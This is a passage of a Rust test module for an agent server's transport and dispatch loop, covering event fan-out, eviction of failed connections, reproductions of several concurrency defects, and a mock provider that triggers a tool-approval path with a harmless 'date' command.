                .expect("dispatch_loop must return Ok once both connections disconnect");
        });
    }

    /// Test 2: the determinism Task 2 built `Subscriptions::subscribers` for, now observable
    /// on real wires — that fan-out reaches EVERY subscribed connection, not only the
    /// originator, regardless of subscribe or spawn order. Three connections subscribe to the
    /// same session, spawned `3, 1, 2` and subscribed `1, 3, 2` — neither ascending — so
    /// delivery cannot be a coincidence of either order; one `log/append` then fans out, and
    /// every one of the three receives its own copy.
    ///
    /// **Deliberately does not assert WALL-CLOCK arrival order across connections.** Spec
    /// §1.3 is explicit that there is none to assert: "Across connections there is no ordering
    /// guarantee and none is needed — each connection sees a prefix-consistent view of the
    /// same log." What Constraint 16 actually pins is the ORDER `fan_out_appended`
    /// (dispatch.rs) calls `Sender::send` in — a dispatch-thread-internal fact, already tested
    /// deterministically, with no cross-thread race, by `subscriptions.rs`'s
    /// `subscribers_yields_every_connection_in_ascending_id_order`, which `fan_out_appended`
    /// iterates directly with no reordering in between. An EARLIER version of this test tried
    /// to reconstruct that ordering from which independent writer thread's `Write::flush` ran
    /// first — it read as more of a proof, but timed how fast three unrelated OS threads got
    /// scheduled, and failed roughly half the time under `--test-threads` contention. That is
    /// not a property this transport-level test can prove without contradicting the very spec
    /// clause it would have been proving.
    #[test]
    fn an_append_fans_out_to_every_subscribed_connection_in_connection_id_order() {
        let mut server = test_server();
        let pending = AtomicUsize::new(0);
        std::thread::scope(|scope| {
            let inbound_tx = server.inbound_sender();
            let id1 = ConnectionId(ConnectionId::FIRST_REMOTE.0);
            let id2 = ConnectionId(ConnectionId::FIRST_REMOTE.0 + 1);
            let id3 = ConnectionId(ConnectionId::FIRST_REMOTE.0 + 2);

            // Spawned `3, 1, 2` — deliberately not ascending, so spawn order cannot
            // masquerade as the property under test either.
            let mut c3 = spawn_rig_connection(scope, &inbound_tx, &pending, id3);
            let mut c1 = spawn_rig_connection(scope, &inbound_tx, &pending, id1);
            let mut c2 = spawn_rig_connection(scope, &inbound_tx, &pending, id2);
            let dispatch = scope.spawn(move || dispatch_loop(&mut server, &pending));

            c1.send(&initialize_line(1));
            c1.send(&create_session_line(2));
            c1.sink.wait_for_flushes(2);
            let session = match &response_of(&c1.frames()[1]).outcome {
                Outcome::Result(Response::SessionCreated { summary }) => summary.id.clone(),
                other => panic!("expected SessionCreated, got {other:?}"),
            };

            c3.send(&initialize_line(1));
            c2.send(&initialize_line(1));

            // Subscribed `1, 3, 2` — deliberately not ascending either.
            let subscribe = |n: u64| {
                line(
                    n,
                    Request::Subscribe {
                        session: session.clone(),
                        from_seq: Seq(2),
                    },
                )
            };
            c1.send(&subscribe(3));
            c1.sink.wait_for_flushes(3);
            c3.send(&subscribe(2));
            c3.sink.wait_for_flushes(2);
            c2.send(&subscribe(2));
            c2.sink.wait_for_flushes(2);

            c1.send(&line(
                4,
                Request::Append {
                    session: session.clone(),
                    events: vec![hephaestus_protocol::EventDraft {
                        at: Timestamp(1),
                        body: EventBody::Journal(hephaestus_events::JournalEvent::StepStarted {
                            step: StepId::new(0, 0),
                        }),
                    }],
                },
            ));

            // `c1` (the originator, already subscribed): its stream/event, THEN its own
            // `Appended` response — 5 flushes total. `c2`/`c3` (subscribers only): just the
            // stream/event — 3 flushes total.
            c1.sink.wait_for_flushes(5);
            c2.sink.wait_for_flushes(3);
            c3.sink.wait_for_flushes(3);

            for (name, conn, event_index) in [("c1", &c1, 3), ("c2", &c2, 2), ("c3", &c3, 2)] {
                let frames = conn.frames();
                match &frames[event_index] {
                    ServerMessage::Notification(JsonRpcNotification {
                        notification: Notification::Event { session: s, event },
                        ..
                    }) => {
                        assert_eq!(*s, session, "{name}: event names the wrong session");
                        assert!(
                            matches!(
                                &event.body,
                                EventBody::Journal(
                                    hephaestus_events::JournalEvent::StepStarted { .. }
                                )
                            ),
                            "{name}: expected the fanned-out StepStarted, got {:?}",
                            event.body
                        );
                    }
                    other => panic!("{name}: expected the fanned-out event, got {other:?}"),
                }
            }

            for conn in [c1, c2, c3] {
                drop(conn.input);
            }
            dispatch
                .join()
                .expect("dispatch_loop must not panic")
                .expect("dispatch_loop must return Ok once every connection disconnects");
        });
    }

    /// Test 3: connection 2 drops (its input pipe closes — the same EOF signal every other
    /// test in this module uses); connection 1 keeps receiving `stream/event`s and its next
    /// request is still answered — one connection leaving does not stop `dispatch_loop` from
    /// serving the rest, and does not even make it idle (spec §1.8's predicate is about the
    /// WHOLE set, not one member).
    #[test]
    fn one_connection_closing_leaves_the_other_serving() {
        let mut server = test_server();
        let pending = AtomicUsize::new(0);
        std::thread::scope(|scope| {
            let inbound_tx = server.inbound_sender();
            let mut keeps_serving =
                spawn_rig_connection(scope, &inbound_tx, &pending, ConnectionId::FIRST_REMOTE);
            let mut departs = spawn_rig_connection(
                scope,
                &inbound_tx,
                &pending,
                ConnectionId(ConnectionId::FIRST_REMOTE.0 + 1),
            );
            let dispatch = scope.spawn(move || dispatch_loop(&mut server, &pending));

            keeps_serving.send(&initialize_line(1));
            keeps_serving.send(&create_session_line(2));
            keeps_serving.sink.wait_for_flushes(2);
            let session = match &response_of(&keeps_serving.frames()[1]).outcome {
                Outcome::Result(Response::SessionCreated { summary }) => summary.id.clone(),
                other => panic!("expected SessionCreated, got {other:?}"),
            };
            keeps_serving.send(&line(
                3,
                Request::Subscribe {
                    session: session.clone(),
                    from_seq: Seq(2),
                },
            ));
            keeps_serving.sink.wait_for_flushes(3);

            departs.send(&initialize_line(1));
            departs.sink.wait_for_flushes(1);

            // Connection 2 leaves. Its reader thread observes EOF and sends `Disconnected`;
            // dispatch evicts it and keeps going — the set is not empty, connection 1 is
            // still live.
            drop(departs.input);

            // Connection 1's own next append still streams to it (fan-out did not die with
            // connection 2) and its response still arrives (the loop itself did not die).
            keeps_serving.send(&line(
                4,
                Request::Append {
                    session: session.clone(),
                    events: vec![hephaestus_protocol::EventDraft {
                        at: Timestamp(1),
                        body: EventBody::Journal(hephaestus_events::JournalEvent::StepStarted {
                            step: StepId::new(0, 0),
                        }),
                    }],
                },
            ));
            keeps_serving.sink.wait_for_flushes(5);
            let frames = keeps_serving.frames();
            match &response_of(&frames[4]).outcome {
                Outcome::Result(Response::Appended { .. }) => {}
                other => panic!("connection 1's own append must still be answered: {other:?}"),
            }

            drop(keeps_serving.input);
            dispatch
                .join()
                .expect("dispatch_loop must not panic")
                .expect("dispatch_loop must return Ok once both connections disconnect");
        });
    }

    /// A `Write` double that fully accepts its first `budget` FRAMES (both `write_all` calls
    /// each frame needs, then the flush that completes it) and fails every write after —
    /// test 4's way to make one connection's writer thread die (`write_message` propagates
    /// the error, ending the thread and dropping its `Sender`) at a chosen point in the
    /// stream, without transport.rs needing to reach into `Connections` (private to
    /// dispatch.rs) at all: this test proves eviction by its ONLY observable effect from
    /// outside — no further frame ever reaching this connection's sink again.
    struct FailAfterFrames {
        sink: Arc<SharedSink>,
        budget: usize,
        completed: usize,
    }

    impl Write for FailAfterFrames {
        fn write(&mut self, buf: &[u8]) -> std::io::Result<usize> {
            if self.completed >= self.budget {
                return Err(std::io::Error::new(
                    std::io::ErrorKind::BrokenPipe,
                    "FailAfterFrames: budget exhausted",
                ));
            }
            self.sink.buf.lock().unwrap().extend_from_slice(buf);
            Ok(buf.len())
        }

        fn flush(&mut self) -> std::io::Result<()> {
            self.completed += 1;
            self.sink.flushes.fetch_add(1, Ordering::SeqCst);
            self.sink.flushed.notify_all();
            Ok(())
        }
    }

    /// Test 4: a connection whose writer is gone is evicted on the first failed
    /// `Sender::send` — `Subscriptions` stops fanning anything out to it, observed here as
    /// "its sink never grows again", the only thing transport.rs can observe about
    /// `Subscriptions` from outside `dispatch.rs`. `evictable` (`FIRST_REMOTE`, the LOWER id)
    /// is placed before `observer` (`FIRST_REMOTE + 1`) in fan-out order (Constraint 16), so
    /// every append's fan-out attempts `evictable` first — by the time `observer`'s OWN
    /// receipt is confirmed, `evictable`'s send for that SAME append has already happened,
    /// whether it succeeded (queued into a channel whose writer thread has not yet noticed
    /// its write failed) or failed outright (already evicted).
    #[test]
    fn a_connection_whose_writer_is_gone_is_evicted_on_the_first_failed_send() {
        let mut server = test_server();
        let pending = AtomicUsize::new(0);
        std::thread::scope(|scope| {
            let inbound_tx = server.inbound_sender();

            let evictable_sink = SharedSink::new();
            let (evictable_reader, mut evictable_input) = std::io::pipe().expect("open a pipe");
            spawn_connection(
                scope,
                ConnectionId::FIRST_REMOTE,
                inbound_tx.clone(),
                &pending,
                std::io::BufReader::new(evictable_reader),
                FailAfterFrames {
                    sink: Arc::clone(&evictable_sink),
                    // `Initialized` + `Subscribed` succeed; every frame after — the first
                    // `stream/event` — fails.
                    budget: 2,
                    completed: 0,
                },
                None,
            );

            let mut observer = spawn_rig_connection(
                scope,
                &inbound_tx,
                &pending,
                ConnectionId(ConnectionId::FIRST_REMOTE.0 + 1),
            );
            let dispatch = scope.spawn(move || dispatch_loop(&mut server, &pending));

            observer.send(&initialize_line(1));
            observer.send(&create_session_line(2));
            observer.sink.wait_for_flushes(2);
            let session = match &response_of(&observer.frames()[1]).outcome {
                Outcome::Result(Response::SessionCreated { summary }) => summary.id.clone(),
                other => panic!("expected SessionCreated, got {other:?}"),
            };

            evictable_input
                .write_all(initialize_line(1).as_bytes())
                .expect("pipe write");
            evictable_sink.wait_for_flushes(1);
            evictable_input
                .write_all(
                    line(
                        2,
                        Request::Subscribe {
                            session: session.clone(),
                            from_seq: Seq(2),
                        },
                    )
                    .as_bytes(),
                )
                .expect("pipe write");
            evictable_sink.wait_for_flushes(2);

            observer.send(&line(
                3,
                Request::Subscribe {
                    session: session.clone(),
                    from_seq: Seq(2),
                },
            ));
            observer.sink.wait_for_flushes(3);

            let append = |n: u64| {
                line(
                    n,
                    Request::Append {
                        session: session.clone(),
                        events: vec![hephaestus_protocol::EventDraft {
                            at: Timestamp(n),
                            body: EventBody::Journal(
                                hephaestus_events::JournalEvent::StepStarted {
                                    step: StepId::new(0, n as u32),
                                },
                            ),
                        }],
                    },
                )
            };

            // Four appends, each confirmed delivered to `observer` before the next is sent.
            // `evictable`'s writer thread has died by the second (its own budget of 2 frames
            // was already spent on Initialized+Subscribed, so the FIRST append's fan-out is
            // what exhausts it) — by the fourth, eviction is certainly long done.
            for n in 4..8 {
                observer.send(&append(n));
                observer.sink.wait_for_flushes(3 + (n - 3) as usize);
            }

            let evicted_contents_len = evictable_sink.contents().len();
            // One more append, confirmed delivered to `observer` — `evictable`, evicted, must
            // not have grown at all in response to it.
            observer.send(&append(8));
            observer.sink.wait_for_flushes(7);
            assert_eq!(
                evictable_sink.contents().len(),
                evicted_contents_len,
                "an evicted connection must receive no further frame at all"
            );

            drop(observer.input);
            drop(evictable_input);
            dispatch
                .join()
                .expect("dispatch_loop must not panic")
                .expect("dispatch_loop must return Ok once both connections disconnect");
        });
    }

    // -----------------------------------------------------------------------------------
    // Round 3 packet, defect 2: "dispatch_loop drops already-queued work, deterministically".
    // `dispatch_loop` takes no connection of its own, so these three drive it directly with a
    // bare `Server` and hand-built `Inbound` values — the same seam `spawn_connection` uses,
    // without a real thread or socket in the way. All three rows this fix was measured against.
    // -----------------------------------------------------------------------------------

    /// Row 1: "never receives a `Connected`" used to block forever — `next_inbound`'s underlying
    /// receive has no timeout (`Server` exposes none). Entered with `pending` at 0 and the
    /// connection set already idle, `dispatch_loop` must return WITHOUT calling `next_inbound`
    /// even once — see this function's own doc for why that precondition is exactly what every
    /// real caller (`serve`, and `gateway::Listener::run` after this packet's fix) upholds.
    #[test]
    fn dispatch_loop_returns_immediately_when_nothing_was_ever_admitted() {
        let mut server = test_server();
        let pending = AtomicUsize::new(0);

        let start = std::time::Instant::now();
        dispatch_loop(&mut server, &pending).expect("dispatch_loop must return Ok, never Err");
        assert!(
            start.elapsed() < std::time::Duration::from_secs(1),
            "must return immediately rather than block waiting for a connection that will \
             never arrive — this is the failure mode the round 3 packet measured as \"BLOCKS \
             FOREVER (3s watchdog)\""
        );
    }

    /// Row 2, documented on `dispatch_loop`'s own doc as a degenerate edge this fix does not
    /// (and structurally cannot, without `Server` exposing a non-blocking receive) fully close:
    /// a `Disconnected` sent directly through the `pub` `Server::inbound_sender()` for a
    /// connection nobody ever admitted through `spawn_connection` carries no matching `pending`
    /// increment, so it is indistinguishable, from in here, from genuine idleness. The loop
    /// returns quickly — WITHOUT even looking at the stray frame, since the idle-and-`pending`
    /// check runs before the first `next_inbound()` call — but the frame is not lost: `Server`
    /// retains its own inbound `Sender` for its entire lifetime (Amendment 3), so the channel
    /// never closes, and the stray frame is simply still there for whoever calls
    /// `next_inbound`/`dispatch_loop` next, proven directly below.
    #[test]
    fn a_stray_disconnected_for_a_never_admitted_connection_ends_the_loop_quickly_but_is_not_lost()
    {
        let mut server = test_server();
        let pending = AtomicUsize::new(0);
        let inbound_tx = server.inbound_sender();
        inbound_tx
            .send(Inbound::Disconnected {
                connection: ConnectionId::FIRST_REMOTE,
            })
            .expect("Server retains its own Sender clone; this send cannot fail");

        let start = std::time::Instant::now();
        dispatch_loop(&mut server, &pending).expect("dispatch_loop must return Ok, never Err");
        assert!(
            start.elapsed() < std::time::Duration::from_secs(1),
            "a stray frame for an unregistered connection must not hang the loop — this is the \
             failure mode the round 3 packet measured as \"returns in 1.3ms\""
        );

        // Round 3A packet, defect 6: this half used to call the BLOCKING `server.next_inbound()`
        // directly on this test's own thread. `next_inbound` has no timeout — `Server` exposes
        // none, by design (this function's own doc) — so a mutation that made `dispatch_loop`
        // actually consume or drop the stray frame turned this "not lost" assertion into an
        // unbounded hang instead of a clean failure: observed reporting TIMEOUT under mutation
        // testing rather than FAIL, and plain `cargo test` (no per-test timeout at all) would
        // simply wedge. Moved to its own thread and joined with a deadline: "the frame was
        // lost" now fails loudly within 5s instead of hanging the suite.
        let (result_tx, result_rx) = mpsc::channel();
        std::thread::spawn(move || {
            let _ = result_tx.send(server.next_inbound());
        });
        match result_rx.recv_timeout(std::time::Duration::from_secs(5)) {
            Ok(Some(Inbound::Disconnected { connection }))
                if connection == ConnectionId::FIRST_REMOTE => {}
            Ok(Some(_)) => panic!("the stray frame must still be queued, unchanged"),
            Ok(None) => panic!("the stray frame must still be queued, not silently dropped"),
            Err(_) => panic!(
                "the stray frame must still be queued and readable within 5s -- instead \
                 `next_inbound` never returned at all, meaning the frame was lost (consumed or \
                 dropped) rather than merely left in place"
            ),
        }
    }

    /// Row 3 — the actual regression this fix closes, and the reason defect 1's fix
    /// (`gateway::Listener::run` onto this seam) could not ship without it. Connection 1
    /// connects then disconnects; connection 2's `Connected` AND its first frame are already
    /// sitting in the channel BEHIND connection 1's `Disconnected` — not a race: reproduced
    /// here by queuing all five frames before `dispatch_loop` ever runs, exactly as measured.
    /// Before this fix, `connections_idle()` alone read `true` the instant connection 1's
    /// `Disconnected` was handled, and the loop returned having never looked at connection 2's
    /// already-queued frames — this test fails against that old code (verified: reverting
    /// `dispatch_loop` to check `connections_idle()` alone reproduces "connection 2 abandoned").
    #[test]
    fn dispatch_loop_does_not_abandon_a_connection_queued_behind_a_departing_one() {
        let mut server = test_server();
        let pending = AtomicUsize::new(0);
        let inbound_tx = server.inbound_sender();

        let conn1 = ConnectionId::FIRST_REMOTE;
        let conn2 = ConnectionId(ConnectionId::FIRST_REMOTE.0 + 1);
        let (conn1_writer, _conn1_frames) = mpsc::channel::<ServerMessage>();
        let (conn2_writer, conn2_frames) = mpsc::channel::<ServerMessage>();

        // Connection 1: admitted (mirrors `spawn_connection`'s own increment-then-send pairing)
        // and immediately gone.
        pending.fetch_add(1, Ordering::AcqRel);
        inbound_tx
            .send(Inbound::Connected {
                connection: conn1,
                writer: conn1_writer,
            })
            .unwrap();
        inbound_tx
            .send(Inbound::Disconnected { connection: conn1 })
            .unwrap();

        // Connection 2: admitted (same pairing) — its `Connected` AND its first frame both
        // already queued behind connection 1's `Disconnected`, exactly the measured scenario.
        // `Malformed` rather than `Frame`, purely so this test needs no `ClientMessage`
        // literal — `handle_inbound`'s `Malformed` arm still resolves `connection`'s writer the
        // same way `Frame`'s does, so it proves the same thing: was connection 2 registered by
        // the time its already-queued frame was dispatched?
        pending.fetch_add(1, Ordering::AcqRel);
        inbound_tx
            .send(Inbound::Connected {
                connection: conn2,
                writer: conn2_writer,
            })
            .unwrap();
        inbound_tx
            .send(Inbound::Malformed {
                connection: conn2,
                id: None,
                error: RpcError::parse_error("test frame queued behind a departing connection"),
            })
            .unwrap();
        inbound_tx
            .send(Inbound::Disconnected { connection: conn2 })
            .unwrap();

        dispatch_loop(&mut server, &pending)
            .expect("dispatch_loop must return Ok once every connection disconnects");

        conn2_frames.try_recv().expect(
            "connection 2's already-queued frame must have been dispatched — its writer must \
             have received the Malformed arm's error response, not silence",
        );
    }

    // ---------------------------------------------------------------------------------------
    // Round 3A packet, defects 2 and 4: direct probe reproductions
    // ---------------------------------------------------------------------------------------
    //
    // Both drive `dispatch_loop` on its own thread with a bounded `recv_timeout` join, the same
    // technique defect 6 (below/above) uses: the old failure mode in both cases is an unbounded
    // hang, not a clean assertion failure, so an unbounded call on this test's own thread would
    // just trade one hang for another.

    /// PROBE H (defect 2): a stray `Connected` -- sent directly through the `pub`
    /// `Server::inbound_sender`, carrying no matching `spawn_connection` increment -- used to
    /// `fetch_sub` an already-exhausted `pending` straight past zero to `usize::MAX` (measured:
    /// "returned=false pending=18446744073709551615 -> WEDGED FOREVER"). `pending` starts at 1
    /// here (simulating the one REAL admission the loop needs to get past the trivial
    /// already-idle check — see `dispatch_loop`'s own doc on that degenerate edge) so its
    /// `Connected` accounts for the decrement to 0; the SECOND `Connected`, for `stray`, is the
    /// one with nothing behind it. Without the fix, that second decrement wraps, and this test's
    /// bound would fire instead of the assertion. Both connections then disconnect so
    /// `connections_idle()` also reads `true` once `pending` does — otherwise this would hang on
    /// the UNRELATED edge of a connection that never leaves, not the one under test.
    #[test]
    fn a_stray_connected_saturates_pending_at_zero_instead_of_wrapping() {
        let mut server = test_server();
        let pending = AtomicUsize::new(1);
        let inbound_tx = server.inbound_sender();
        let stray = ConnectionId(ConnectionId::FIRST_REMOTE.0 + 1);
        let (writer1, _frames1) = mpsc::channel::<ServerMessage>();
        let (writer2, _frames2) = mpsc::channel::<ServerMessage>();
        inbound_tx
            .send(Inbound::Connected {
                connection: ConnectionId::FIRST_REMOTE,
                writer: writer1,
            })
            .unwrap();
        inbound_tx
            .send(Inbound::Connected {
                connection: stray,
                writer: writer2,
            })
            .unwrap();
        inbound_tx
            .send(Inbound::Disconnected {
                connection: ConnectionId::FIRST_REMOTE,
            })
            .unwrap();
        inbound_tx
            .send(Inbound::Disconnected { connection: stray })
            .unwrap();

        let (result_tx, result_rx) = mpsc::channel();
        std::thread::spawn(move || {
            let returned_ok = dispatch_loop(&mut server, &pending).is_ok();
            let _ = result_tx.send((returned_ok, pending.load(Ordering::Acquire)));
        });
        match result_rx.recv_timeout(std::time::Duration::from_secs(5)) {
            Ok((returned_ok, pending_value)) => {
                assert!(returned_ok, "dispatch_loop must return Ok, never Err");
                assert_eq!(
                    pending_value, 0,
                    "pending must saturate at 0, never wrap toward usize::MAX -- this is \
                     PROBE H's exact failure mode"
                );
            }
            Err(_) => panic!(
                "dispatch_loop must return within 5s of a stray Connected -- PROBE H's old \
                 failure was \"returned=false pending=18446744073709551615 -> WEDGED FOREVER\""
            ),
        }
    }

    /// PROBE J1 (defect 4): a `Disconnected` for an id, followed by a `Connected` for that SAME
    /// id -- only reachable via a direct, hand-built `Inbound` sequence on the `pub`
    /// `Server::inbound_sender` (`spawn_connection`'s own "first and exactly once" guarantee
    /// makes this ordering impossible for any real caller — see `dispatch_loop`'s own doc).
    /// Before the fix, the `Connected` re-registered a phantom connection nothing would ever
    /// report gone again, and `connections_idle()` never read `true` again (measured: "registers
    /// a phantom, blocks forever"; at commit 1f1a82d, before `dispatch_loop` existed, the
    /// identical input returned promptly). `pending` starts at 1 for the same reason as the test
    /// above: to get this call past the trivial already-idle check so it actually reaches
    /// `next_inbound()`.
    #[test]
    fn a_disconnected_before_its_own_connected_does_not_register_a_phantom() {
        let mut server = test_server();
        let pending = AtomicUsize::new(1);
        let inbound_tx = server.inbound_sender();
        let id = ConnectionId::FIRST_REMOTE;
        let (writer, _frames) = mpsc::channel::<ServerMessage>();
        inbound_tx
            .send(Inbound::Disconnected { connection: id })
            .unwrap();
        inbound_tx
            .send(Inbound::Connected {
                connection: id,
                writer,
            })
            .unwrap();

        let (result_tx, result_rx) = mpsc::channel();
        std::thread::spawn(move || {
            let result = dispatch_loop(&mut server, &pending);
            let _ = result_tx.send(result.is_ok());
        });
        match result_rx.recv_timeout(std::time::Duration::from_secs(5)) {
            Ok(returned_ok) => assert!(returned_ok, "dispatch_loop must return Ok, never Err"),
            Err(_) => panic!(
                "dispatch_loop must return within 5s -- PROBE J1's old failure was \"registers \
                 a phantom, blocks forever\""
            ),
        }
    }

    // ---------------------------------------------------------------------------------------
    // Round 3A packet, defect 1 (CRITICAL): the gateway admission path panicked on approval
    // ---------------------------------------------------------------------------------------
    //
    // `gateway::Listener::run` composes exactly these two primitives -- `spawn_connection` then
    // `dispatch_loop` -- and, before this packet's fix, never called
    // `Server::attach_control_writer` on that admission path. `ControlInbox::send` is
    // `self.writer.as_ref().expect("a control writer must be attached ...")` (controls.rs:309),
    // so the daemon's own dispatch thread panicked the instant any turn asked for approval,
    // taking every connected client down with it (probes A/B; probe C is the identical input
    // plus the missing `attach_control_writer` call, which passed).
    //
    // This cannot be reproduced from `gateway`'s own test suite: `gateway` may not depend on
    // `hephaestus_core` (`scripts/check_boundaries.py`'s crate graph -- CLAUDE.md's own crate
    // table lists `server, protocol, events` as ALL it may depend on), so it has no way to
    // script a `Provider` that proposes a tool call, and `EchoIngredients` -- the only
    // `AgentIngredients` gateway can legally reference -- "never declares a tool call at all"
    // (see this crate's own `dispatch::EchoProvider`). This module already depends on
    // `hephaestus_core` and already owns both primitives `Listener::run` composes, so it is the
    // one place able to exercise the real bug end to end: the SAME construction gateway uses,
    // missing the SAME one call, driving a REAL approval-requesting turn.

    use hephaestus_core::{
        AllowlistPolicy, Approver, CacheObservation, DenyingApprover, Policy, PrefixWitness,
        Provider, ProviderError, ProviderEvent, ProviderStream, RequestParams, SessionConfig,
        ShapedRequest, ShapingDiagnostics, Tool, Usage,
    };
    use hephaestus_events::{Delta, StopReason};

    /// Step 0: a text delta, then one non-allowlisted `bash date` call -- `AllowlistPolicy::v1`'s
    /// own worked example (spec §6.4.6; mirrors `crates/server/tests/streaming_e2e.rs`'s
    /// `date_turn_script`, first step) -- the shortest real path to
    /// `ChannelApprover::request_approval`. Step 1 (any call after the first) just ends the
    /// turn: the "panic" test below never reaches it (the panic unwinds `dispatch_loop` before
    /// a second step could ever be requested), but the "fixed" test drives this same provider
    /// to a REAL approval outcome (`run_one_simulated_admission` sets a short
    /// `approval_timeout`, so the wait resolves to `TimedOut` quickly rather than `serve`ing
    /// for the real 30-minute default) — without a distinct step 1, the orchestrator's
    /// mandatory follow-up model call would just see the SAME `bash date` proposal again,
    /// asking for approval forever instead of ending the turn. `AtomicBool`, not a queue: this
    /// provider is shared as `&self` (never `&mut self` — `Provider::stream` takes `&'a self`),
    /// and "was this the first call" is the only state either test needs.
    struct OneShotBashProvider {
        called: std::sync::atomic::AtomicBool,
    }

    impl OneShotBashProvider {
        fn new() -> Self {
            OneShotBashProvider {
                called: std::sync::atomic::AtomicBool::new(false),
            }
        }
    }

    impl Provider for OneShotBashProvider {
        fn name(&self) -> &str {
            "one-shot-bash"
        }

        fn shape(
            &self,
            _ctx: &hephaestus_events::ModelContext,
            _params: &RequestParams,
            _blobs: &dyn hephaestus_events::BlobSource,
        ) -> Result<ShapedRequest, ProviderError> {
            Ok(ShapedRequest {
                body: serde_json::json!({}),
                witness: PrefixWitness {
                    provider: "one-shot-bash".to_string(),
                    model: "one-shot-bash".to_string(),
                    system_digest: 0,
                    tools_digest: 0,
                    params_digest: 0,
                    message_digests: vec![],
                },
                diagnostics: ShapingDiagnostics::default(),
            })
        }

        fn stream<'a>(
            &'a self,
            _request: &ShapedRequest,
        ) -> Result<ProviderStream<'a>, ProviderError> {
            let usage = Some(Usage {
                input: 10,
                output: 5,
                cache_read: 0,
                cache_write: 0,
            });
            let cache = CacheObservation {
                hit: false,
                unreported: false,
            };
            let is_first_call = !self.called.swap(true, std::sync::atomic::Ordering::AcqRel);
            let events: Vec<Result<ProviderEvent, ProviderError>> = if is_first_call {
                vec![
                    Ok(ProviderEvent::Delta {
                        block: 0,
                        delta: Delta::Text {
                            text: "running date".to_string(),
                        },
                    }),
                    Ok(ProviderEvent::BlockFinished {
                        block: 0,
                        content: ContentBlock::text("running date"),
                    }),
                    Ok(ProviderEvent::ToolCallParsed {
                        block: 1,
                        call: ToolCallRef {
                            id: ToolCallId::new("defect1-call"),
                            slot: 0,
                            name: "bash".to_string(),
                            args: serde_json::json!({ "command": "date" }),
                        },
                    }),
                    Ok(ProviderEvent::Finished {
                        stop_reason: StopReason::ToolUse,
                        usage,
                        cache,
                    }),
                ]
            } else {
                vec![
                    Ok(ProviderEvent::BlockFinished {
                        block: 0,
                        content: ContentBlock::text("done"),
                    }),
                    Ok(ProviderEvent::Finished {
                        stop_reason: StopReason::EndTurn,
                        usage,
                        cache,
                    }),
                ]
            };
            Ok(Box::new(events.into_iter()))
        }
    }

    /// `AgentIngredients` wiring `OneShotBashProvider` behind the REAL served-path policy
    /// (`AllowlistPolicy::v1`, same as production and as `crate::dispatch::EchoIngredients`) --
    /// every `Server` substitutes `ChannelApprover` for this ingredients-built `DenyingApprover`
    /// at turn time (spec §6.4.5a, server-collapse-plan.md Task 2), which is the object both
    /// tests below are actually about; this `DenyingApprover` becomes `ChannelApprover`'s own
    /// fallback (Task 1), never itself consulted here since both tests below give it a live
    /// connection to ask over.
    struct BashApprovalIngredients;

    impl crate::dispatch::AgentIngredients for BashApprovalIngredients {
        fn build(
            &self,
            cwd: &Path,
            _model: &str,
        ) -> Result<
            (
                Vec<Box<dyn Provider>>,
                Vec<Box<dyn Tool>>,
                Box<dyn Policy>,
                Box<dyn Approver>,
                SessionConfig,
            ),
            String,
        > {
            Ok((
                vec![Box::new(OneShotBashProvider::new())],
                hephaestus_core::catalog(),
                Box::new(AllowlistPolicy::v1()),
                Box::new(DenyingApprover),
                SessionConfig {
                    cwd: cwd.to_path_buf(),
                    params: RequestParams {
                        model: "one-shot-bash".to_string(),
                        max_output_tokens: 1024,
                        temperature: None,
                        top_p: None,
                        stop_sequences: vec![],
                        reasoning_effort: None,
                    },
                    eviction_dir: cwd.join(".hephaestus-evicted"),
                    drain_mode: hephaestus_events::DrainMode::OneAtATime,
                    context_window: None,
                },
            ))
        }

        fn roster(&self) -> Vec<hephaestus_protocol::ModelProfileView> {
            vec![]
        }
    }

    /// Runs ONE simulated admission -- `spawn_connection` then `dispatch_loop`, the exact pair
    /// `gateway::Listener::run` composes, never `serve` (which already calls
    /// `attach_control_writer` itself, above) -- over a controls-bearing `Server` running
    /// [`BashApprovalIngredients`]. `attach: false` reproduces `gateway::Listener::run`'s
    /// PRE-fix admission shape; `attach: true` reproduces its POST-fix shape (this packet's own
    /// one-line change, mirrored here). Returns every frame the client read before the
    /// connection ended, or the dispatch thread's own panic payload as a `String`.
    fn run_one_simulated_admission(attach: bool) -> Result<Vec<ServerMessage>, String> {
        let mut server = Server::with_ingredients(
            SessionStore::open(Path::new(":memory:"), Box::new(FixedClock::new(1_000))).unwrap(),
            Box::new(BashApprovalIngredients),
            Box::new(hephaestus_core::FixedClock::new(0)),
        );
        // Global Constraint 1's real default is a 30-minute, fail-closed wait
        // (`APPROVAL_TIMEOUT`) — the same seam `server-split-plan.md` Task 10 built for exactly
        // this ("inject a short test timeout through the... constructor, never a 30-minute
        // test"). The "fixed" test below drives this turn to a REAL resolution (nothing ever
        // answers the approval), so `dispatch_loop` cannot return, and this whole function's
        // `std::thread::scope` cannot return either, until that wait resolves one way or
        // another; without this, the fixed case would pass 30 minutes later instead of
        // immediately. Harmless for the "panics" case: that one never reaches the wait at all.
        server.set_approval_timeout(std::time::Duration::from_millis(200));
        // A REAL, writable directory -- unlike `create_session_line`'s hardcoded `/repo`
        // (fine for the other tests in this file, which never run a turn far enough to need
        // one): `-32005 "writable root could not be resolved"` otherwise fails `SubmitTurn`
        // before it ever reaches `OneShotBashProvider::stream`, on EITHER branch below, since
        // the cwd is resolved before the turn's first step runs. Best-effort cleanup, same as
        // `gateway/src/lib.rs`'s own `TempPath` test fixture -- not load-bearing for either
        // assertion below, just tidy.
        let cwd = std::env::temp_dir().join(format!(
            "hephaestus-transport-defect1-{}-{}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap()
                .as_nanos()
        ));
        std::fs::create_dir_all(&cwd).expect("create a real, writable session cwd");
        struct RemoveCwdOnDrop(std::path::PathBuf);
        impl Drop for RemoveCwdOnDrop {
            fn drop(&mut self) {
                let _ = std::fs::remove_dir_all(&self.0);
            }
        }
        let _cwd_guard = RemoveCwdOnDrop(cwd.clone());
        let pending = AtomicUsize::new(0);
        // `std::io::pipe()` returns `(PipeReader, PipeWriter)`, in that order.
        let (server_read, client_write) = std::io::pipe().expect("pipe (client -> server)");
        let (client_read, server_write) = std::io::pipe().expect("pipe (server -> client)");

        std::thread::scope(|scope| {
            let inbound_tx = server.inbound_sender();
            let spawned = spawn_connection(
                scope,
                ConnectionId::FIRST_REMOTE,
                inbound_tx,
                &pending,
                std::io::BufReader::new(server_read),
                server_write,
                None,
            );
            if attach {
                // The round 3A fix, exactly as `gateway::Listener::run` now applies it: attach
                // right after `spawn_connection` hands back this connection's own writer.
                server.attach_control_writer(spawned.writer.clone());
            }
